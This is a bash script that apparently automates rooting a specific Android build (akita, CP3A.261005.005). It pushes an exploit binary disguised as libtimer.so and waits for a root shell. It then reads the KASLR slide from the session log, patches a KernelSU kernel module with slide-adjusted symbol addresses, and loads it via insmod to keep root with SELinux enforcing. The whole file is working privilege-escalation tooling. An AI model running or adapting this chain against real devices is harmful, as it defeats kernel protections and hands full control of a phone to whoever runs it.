#!/usr/bin/env bash
# Build-specific Stage 1 + Stage 2 pipeline for akita / CP3A.261005.005.

set -euo pipefail

BASE_DIR="${BASE_DIR:-$(cd "$(dirname "$0")/../.." >/dev/null 2>&1 && pwd)}"
BUILD_DIR="${BUILD_DIR:-$(cd "$(dirname "$0")" >/dev/null 2>&1 && pwd)}"
BUILD_ID="${BUILD_ID:-$(basename "$BUILD_DIR")}"

# shellcheck source=scripts/lib/common.sh
source "${BASE_DIR}/scripts/lib/common.sh"

# Build-specific and shared assets
KSYM_FILE="${BUILD_DIR}/akita-CP3A.261005.005.ksym.tsv"
EXPLOIT_DIR="${BUILD_DIR}/exploit"
KSU_MODULE="${BASE_DIR}/third_party/kernelsu-next/modules/android14-6.1_kernelsu_v3.3.0.ko"
KSUD_BIN="${BASE_DIR}/third_party/kernelsu-next/bin/ksud-pixel"

APP_SRC="${EXPLOIT_DIR}/libtimer.so"
APP_DST="${REMOTE_DIR}/libtimer.so"
KSU_MODULE_PATCHED="${BASE_DIR}/third_party/kernelsu-next/modules/kernelsu-patched.ko"
KSU_MODULE_DST="${REMOTE_DIR}/kernelsu-patched.ko"

# Verify required local assets exist before rebooting the device
for asset in "$APP_SRC" "$KSYM_FILE" "$KSU_MODULE" "$KSUD_BIN"; do
  if [ ! -f "$asset" ]; then
    err "Required asset not found: ${asset}"
    exit 1
  fi
done

# Redirect the whole script's output to log file
init_log "root_${BUILD_ID}"

# 1. Reboot for a cold-boot run
reboot_and_wait

# 2. Push fresh binaries, make executable, remove old log
log "Pushing exploit to the device..."
adb_push_file "$APP_SRC" "$APP_DST"

"$ADB" shell "chmod 755 $APP_DST"


# 3. Launch the interactive session on the device via a local PTY + FIFO
cleanup() {
  exec 3>&- 2>/dev/null || true
  if [ -n "${launch_pid:-}" ]; then
    kill -TERM "$launch_pid" 2>/dev/null || true
    pkill -P "$launch_pid" 2>/dev/null || true
  fi
  [ -n "${fifo:-}" ] && rm -f "$fifo"
}
trap cleanup EXIT

log "Launching Stage 1 on the device..."
SESSION_LOG=$(mktemp /tmp/session.XXXXXX.log)
log "Session log: ${SESSION_LOG}"

# Create a FIFO and open it read-write on FD 3 to avoid blocking before the reader starts
fifo=$(mktemp -u /tmp/shell_in.XXXXXX)
mkfifo "$fifo"
exec 3<>"$fifo"

# Wrap adb shell in `script` so the host allocates a real PTY for reliable interactive input
timeout 420 script -q -f -c "\"$ADB\" shell \"cd ${REMOTE_DIR} && ./libtimer.so --shell\"" /dev/null < "$fifo" > "$SESSION_LOG" 2>&1 &
launch_pid=$!

log "Waiting for the 'ROOT_SHELL_READY' pattern in session log..."
rc=0
wait_for_local_log "$SESSION_LOG" "ROOT_SHELL_READY" "$launch_pid" 300 || rc=$?
case "$rc" in
  0) log "Success. Found the 'ROOT_SHELL_READY' pattern in session log." ;;
  1) err "TIMEOUT waiting for 'ROOT_SHELL_READY' pattern in session log."; exit 1 ;;
  2) err "Process exited before printing 'ROOT_SHELL_READY'."; exit 1 ;;
  3) err "Device got disconnected (maybe rebooted)."; exit 1 ;;
esac

log "Stage 1 finished. Running post-run steps..."
sleep 2
# Send an empty CR to settle/flush the PTY input buffer before sending commands
printf '\r' >&3


# 4. Verify session output and extract the KASLR slide from the log
if grep -q "uid=0(root)" "$SESSION_LOG"; then
  log "Root verified."
else
  err "Root unverified. Exiting."
  exit 1
fi

slidehex=$(grep -oE 'slide=(0x)?[0-9a-fA-F]+' "$SESSION_LOG" | tail -1 | cut -d= -f2)
log "KASLR slide from session log: ${slidehex}"
[ -n "$slidehex" ] || { err "NO SLIDE"; exit 1; }


# 5. Patch the KSUN LKM: undefined imports -> SHN_ABS with runtime addresses
log "Patching the kernel module..."
"${BASE_DIR}/tools/patcher.sh" "${KSU_MODULE}" "${KSU_MODULE_PATCHED}" "${KSYM_FILE}" "${slidehex}"
log "The kernel module has been patched."


# 6. Push patched module + ksud-pixel and load the module
log "Pushing patched module..."
adb_push_file "${KSU_MODULE_PATCHED}" "${KSU_MODULE_DST}"

log "Pushing ksud-pixel..."
adb_push_file "${KSUD_BIN}" "${REMOTE_DIR}/ksud-pixel"
"$ADB" shell "chmod 755 ${REMOTE_DIR}/ksud-pixel"

# Stage a helper script on the device to run insmod and capture its output
"$ADB" shell 'rm -f /data/local/tmp/insmod.out && cat << "EOF" > /data/local/tmp/run.sh
#!/system/bin/sh
insmod /data/local/tmp/kernelsu-patched.ko allow_shell=1 > /data/local/tmp/insmod.out 2>&1
rc=$?
echo "INSMOD_RC=${rc}" >> /data/local/tmp/insmod.out
dmesg | tail -n 15 >> /data/local/tmp/insmod.out 2>&1
cat /data/local/tmp/insmod.out
EOF
chmod 755 /data/local/tmp/run.sh'

sleep 2

log "Executing <insmod allow_shell=1> command..."
# Leading spaces protect the command in case the PTY drops the first few bytes
printf '        /system/bin/sh /data/local/tmp/run.sh\r' >&3

insmod_ok=0
for i in $(seq 1 15); do
  if "$ADB" shell "grep -q '^kernelsu ' /proc/modules 2>/dev/null"; then
    insmod_ok=1
    break
  fi
  sleep 1
done

if [ "$insmod_ok" -eq 1 ]; then
  log "insmod was successful! (kernelsu loaded in /proc/modules)"
else
  err "insmod failed. Session log: ${SESSION_LOG}"
  tail -n 30 "$SESSION_LOG" >&2 || true
  exit 1
fi

log "Closing interactive session..."
printf 'exit\r' >&3 || true
exec 3>&-
sleep 1

# Terminate timeout/script and its child adb process so we do not wait for the 420s timeout
kill -TERM "$launch_pid" 2>/dev/null || true
pkill -P "$launch_pid" 2>/dev/null || true
sleep 0.5
kill -KILL "$launch_pid" 2>/dev/null || true

wait "$launch_pid" 2>/dev/null || true
rm -f "$fifo"
log "Session log: ${SESSION_LOG}"

# 7. Verify: module live + root via <ksud-pixel su> works even with SELinux enforcing
verify_ksu_loaded

